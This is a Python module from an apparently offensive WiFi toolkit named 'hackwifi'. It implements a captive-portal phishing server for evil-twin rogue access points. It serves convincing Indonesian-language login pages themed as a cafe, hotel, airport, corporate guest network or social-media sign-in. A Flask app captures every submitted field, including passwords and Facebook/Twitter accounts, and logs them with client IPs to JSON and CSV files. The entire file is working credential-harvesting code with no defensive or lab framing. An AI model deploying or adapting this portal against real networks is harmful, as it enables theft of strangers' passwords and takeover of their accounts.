"""
portal.py - Captive Portal Phishing for Evil Twin attacks.

Serves a configurable login portal that captures WiFi credentials from
clients that connect to the rogue access point. Supports multiple themes
(cafe, hotel, airport, corporate, custom) and logs credentials to JSON/CSV.

Usage:
    from hackwifi import portal
    portal.run_portal(ssid="Free_WiFi", theme="cafe", port=80)
"""

import csv
import json
import os
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime
from typing import List, Optional

from . import utils


# ---------------------------------------------------------------------------
# Portal themes (HTML templates)
# ---------------------------------------------------------------------------
THEMES = {
    "cafe": {
        "name": "☕ WiFi Kedai Kopi",
        "title": "Selamat Datang di Kafe",
        "subtitle": "Silakan masuk untuk akses WiFi gratis",
        "color": "#6f4e37",
        "bg": "#fdf6e3",
        "icon": "☕",
        "fields": ["name", "email", "password"],
        "message": "Terima kasih! Nikmati kopi dan WiFi gratis.",
    },
    "hotel": {
        "name": "🏨 WiFi Tamu Hotel",
        "title": "Portal Sambutan Hotel",
        "subtitle": "Masuk dengan nomor kamar dan nama belakang",
        "color": "#1a5276",
        "bg": "#eaf2f8",
        "icon": "🏨",
        "fields": ["room", "lastname", "password"],
        "message": "Selamat datang, tamu! WiFi Anda sudah aktif.",
    },
    "airport": {
        "name": "✈️ WiFi Bandara",
        "title": "WiFi Gratis Bandara",
        "subtitle": "Masuk untuk lanjut ke internet",
        "color": "#154360",
        "bg": "#ebf5fb",
        "icon": "✈️",
        "fields": ["email", "password"],
        "message": "Anda terhubung. Selamat menikmati penerbangan!",
    },
    "corporate": {
        "name": "🏢 Jaringan Tamu Kantor",
        "title": "WiFi Tamu Perusahaan",
        "subtitle": "Masukkan kredensial untuk akses jaringan tamu",
        "color": "#2c3e50",
        "bg": "#ecf0f1",
        "icon": "🏢",
        "fields": ["email", "password", "company"],
        "message": "Akses diberikan. Selamat datang di jaringan tamu.",
    },
    "social": {
        "name": "📱 Portal Masuk Media Sosial",
        "title": "Hubungkan dengan Akun Media Sosial",
        "subtitle": "Masuk dengan media sosial untuk dapat WiFi gratis",
        "color": "#3498db",
        "bg": "#eaf7fd",
        "icon": "📱",
        "fields": ["facebook", "twitter", "password"],
        "message": "Terhubung! Terima kasih sudah masuk.",
    },
    "custom": {
        "name": "🔧 Portal Kustom",
        "title": "Masuk ke WiFi",
        "subtitle": "Silakan masuk untuk melanjutkan",
        "color": "#27ae60",
        "bg": "#eafaf1",
        "icon": "🔧",
        "fields": ["username", "password"],
        "message": "Terima kasih! Anda sekarang terhubung.",
    },
}



FIELD_LABELS = {
    "name": "Nama", "email": "Email", "password": "Kata Sandi",
    "room": "Nomor Kamar", "lastname": "Nama Belakang",
    "company": "Perusahaan", "facebook": "Akun Facebook",
    "twitter": "Akun Twitter", "username": "Nama Pengguna",
}


def _render_portal_html(theme: dict) -> str:
    """Render the login page HTML for a given theme."""
    fields_html = ""
    for f in theme["fields"]:
        label = FIELD_LABELS.get(f.lower(), f.replace("_", " ").title())
        ftype = "password" if "password" in f.lower() else "text"
        fields_html += f'''
        <div class="field">
          <label for="{f}">{label}</label>
          <input type="{ftype}" name="{f}" id="{f}" placeholder="Masukkan {label.lower()}" required>
        </div>'''

    return f'''<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>{theme["title"]}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{
    font-family: 'Segoe UI', -apple-system, sans-serif;
    background: {theme["bg"]};
    display: flex; justify-content: center; align-items: center;
    min-height: 100vh;
  }}
  .portal {{
    background: white; border-radius: 16px; padding: 2.5em;
    box-shadow: 0 8px 32px rgba(0,0,0,0.12); max-width: 420px; width: 90%;
  }}
  .icon {{ font-size: 3em; text-align: center; margin-bottom: 0.3em; }}
  h1 {{ color: {theme["color"]}; text-align: center; margin-bottom: 0.2em; font-size: 1.5em; }}
  .subtitle {{ color: #666; text-align: center; margin-bottom: 1.5em; font-size: 0.95em; }}
  .field {{ margin-bottom: 1em; }}
  label {{ display: block; margin-bottom: 0.3em; color: #444; font-weight: 600; font-size: 0.9em; }}
  input {{
    width: 100%; padding: 0.7em 1em; border: 2px solid #ddd; border-radius: 8px;
    font-size: 1em; transition: border-color 0.2s;
  }}
  input:focus {{ border-color: {theme["color"]}; outline: none; }}
  button {{
    width: 100%; padding: 0.8em; background: {theme["color"]}; color: white;
    border: none; border-radius: 8px; font-size: 1.05em; font-weight: 600;
    cursor: pointer; margin-top: 0.5em; transition: opacity 0.2s;
  }}
  button:hover {{ opacity: 0.85; }}
  .footer {{ text-align: center; margin-top: 1.5em; color: #999; font-size: 0.8em; }}
</style>
</head>
<body>
  <div class="portal">
    <div class="icon">{theme["icon"]}</div>
    <h1>{theme["title"]}</h1>
    <p class="subtitle">{theme["subtitle"]}</p>
    <form method="POST" action="/login">
      {fields_html}
      <button type="submit">Hubungkan</button>
    </form>
    <p class="footer">Didukung oleh HackWiFi Captive Portal</p>
  </div>
</body>
</html>'''


def _render_success_html(theme: dict) -> str:
    """Render the post-login success page."""
    return f'''<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Terhubung</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{
    font-family: 'Segoe UI', sans-serif; background: {theme["bg"]};
    display: flex; justify-content: center; align-items: center; min-height: 100vh;
  }}
  .card {{
    background: white; border-radius: 16px; padding: 3em; text-align: center;
    box-shadow: 0 8px 32px rgba(0,0,0,0.12); max-width: 400px;
  }}
  .check {{ font-size: 4em; color: {theme["color"]}; }}
  h1 {{ color: {theme["color"]}; margin: 0.3em 0; }}
  p {{ color: #666; }}
</style>
</head>
<body>
  <div class="card">
    <div class="check">✓</div>
    <h1>Terhubung!</h1>
    <p>{theme["message"]}</p>
  </div>
</body>
</html>'''


# ---------------------------------------------------------------------------
# Credential logger
# ---------------------------------------------------------------------------
@dataclass
class CredentialLogger:
    """Logs captured credentials to JSON and CSV files."""
    ssid: str
    output_dir: str = "portal_captures"
    json_file: str = ""
    csv_file: str = ""
    credentials: List[dict] = field(default_factory=list)

    def __post_init__(self):
        utils.ensure_dir(self.output_dir)
        stamp = utils.now_stamp()
        self.json_file = os.path.join(self.output_dir, f"creds_{self.ssid}_{stamp}.json")
        self.csv_file = os.path.join(self.output_dir, f"creds_{self.ssid}_{stamp}.csv")
        # Write CSV header
        with open(self.csv_file, "w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["timestamp", "ip", "username", "email", "password", "extra"])

    def log(self, ip: str, form_data: dict):
        """Capture and store credentials from a portal submission."""
        entry = {
            "timestamp": datetime.now().isoformat(),
            "ip": ip,
            **form_data,
        }
        self.credentials.append(entry)
        # Append to JSON
        with open(self.json_file, "a") as f:
            json.dump(entry, f)
            f.write("\n")
        # Append to CSV
        with open(self.csv_file, "a", newline="") as f:
            w = csv.writer(f)
            w.writerow([
                entry["timestamp"], ip,
                form_data.get("username", form_data.get("name", form_data.get("room", ""))),
                form_data.get("email", ""),
                form_data.get("password", ""),
                ";".join(f"{k}={v}" for k, v in form_data.items()
                         if k not in ("username", "name", "room", "email", "password")),
            ])
        utils.log(f"Kredensial tertangkap dari {ip}: {form_data}", "ok", "PORTAL")

    def summary(self) -> dict:
        return {
            "ssid": self.ssid,
            "total_captured": len(self.credentials),
            "json_file": self.json_file,
            "csv_file": self.csv_file,
        }


# ---------------------------------------------------------------------------
# Flask captive portal app
# ---------------------------------------------------------------------------
def create_app(ssid: str, theme_name: str = "cafe", logger: Optional[CredentialLogger] = None):
    """
    Create a Flask captive portal app.

    Args:
        ssid:       the rogue AP's SSID (shown in portal)
        theme_name: one of THEMES keys
        logger:     CredentialLogger instance (created if None)

    Returns:
        Flask app instance
    """
    try:
        from flask import Flask, request, render_template_string
    except ImportError:
        utils.log("Flask belum terpasang. Pasang dengan: pip install flask", "error", "PORTAL")
        raise

    theme = THEMES.get(theme_name, THEMES["custom"])
    login_html = _render_portal_html(theme)
    success_html = _render_success_html(theme)

    if logger is None:
        logger = CredentialLogger(ssid=ssid)

    app = Flask(__name__)
    app.config["SECRET_KEY"] = utils.random_mac()  # random secret

    @app.route("/")
    def index():
        return login_html

    @app.route("/login", methods=["POST"])
    def login():
        ip = request.remote_addr or "unknown"
        form = {k: v for k, v in request.form.items()}
        logger.log(ip, form)
        return success_html

    @app.route("/logo.png")
    def logo():
        # Tiny 1x1 transparent PNG (placeholder logo)
        from flask import Response
        import base64
        png = base64.b64decode(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="
        )
        return Response(png, mimetype="image/png")

    # Store theme & logger on app for external access
    app.theme = theme
    app.logger_cred = logger

    return app


def run_portal(ssid: str = "HackWiFi_Portal", theme: str = "cafe",
               host: str = "0.0.0.0", port: int = 80,
               output_dir: str = "portal_captures",
               block_duration: int = 0) -> dict:
    """
    Launch the captive portal (blocking).

    Args:
        ssid:     rogue AP SSID
        theme:    portal theme (cafe/hotel/airport/corporate/social/custom)
        host:     bind address (0.0.0.0 = all interfaces)
        port:     listen port (80 for captive portal redirect)
        output_dir: where to save captured credentials
        block_duration: stop after N seconds (0 = run until Ctrl+C)

    Returns:
        dict with capture summary
    """
    utils.log(f"Menjalankan captive portal '{ssid}' (tema={theme}) di {host}:{port}", "attack", "PORTAL")

    logger = CredentialLogger(ssid=ssid, output_dir=output_dir)
    app = create_app(ssid, theme, logger)

    utils.log(f"Tema portal tersedia: {', '.join(THEMES.keys())}", "info", "PORTAL")
    utils.log(f"Kredensial akan disimpan ke: {output_dir}/", "info", "PORTAL")

    if block_duration > 0:
        def timed_stop():
            time.sleep(block_duration)
            # Flask can't be easily stopped from another thread; use os._exit
            utils.log(f"Waktu portal habis ({block_duration}s). Mematikan.", "info", "PORTAL")
            os._exit(0)
        threading.Thread(target=timed_stop, daemon=True).start()

    try:
        app.run(host=host, port=port, threaded=True)
    except KeyboardInterrupt:
        utils.log("Portal dihentikan oleh pengguna.", "info", "PORTAL")
    except OSError as e:
        utils.log(f"Portal gagal bind {host}:{port} — {e}. Coba port 8080 atau jalankan sebagai root.", "error", "PORTAL")
        return {"error": str(e), "summary": logger.summary()}

    summary = logger.summary()
    utils.log(f"Sesi portal selesai: {summary['total_captured']} kredensial tertangkap.", "ok", "PORTAL")
    return summary


def list_themes() -> List[dict]:
    """Return available portal themes."""
    return [{"key": k, "name": v["name"], "fields": v["fields"]} for k, v in THEMES.items()]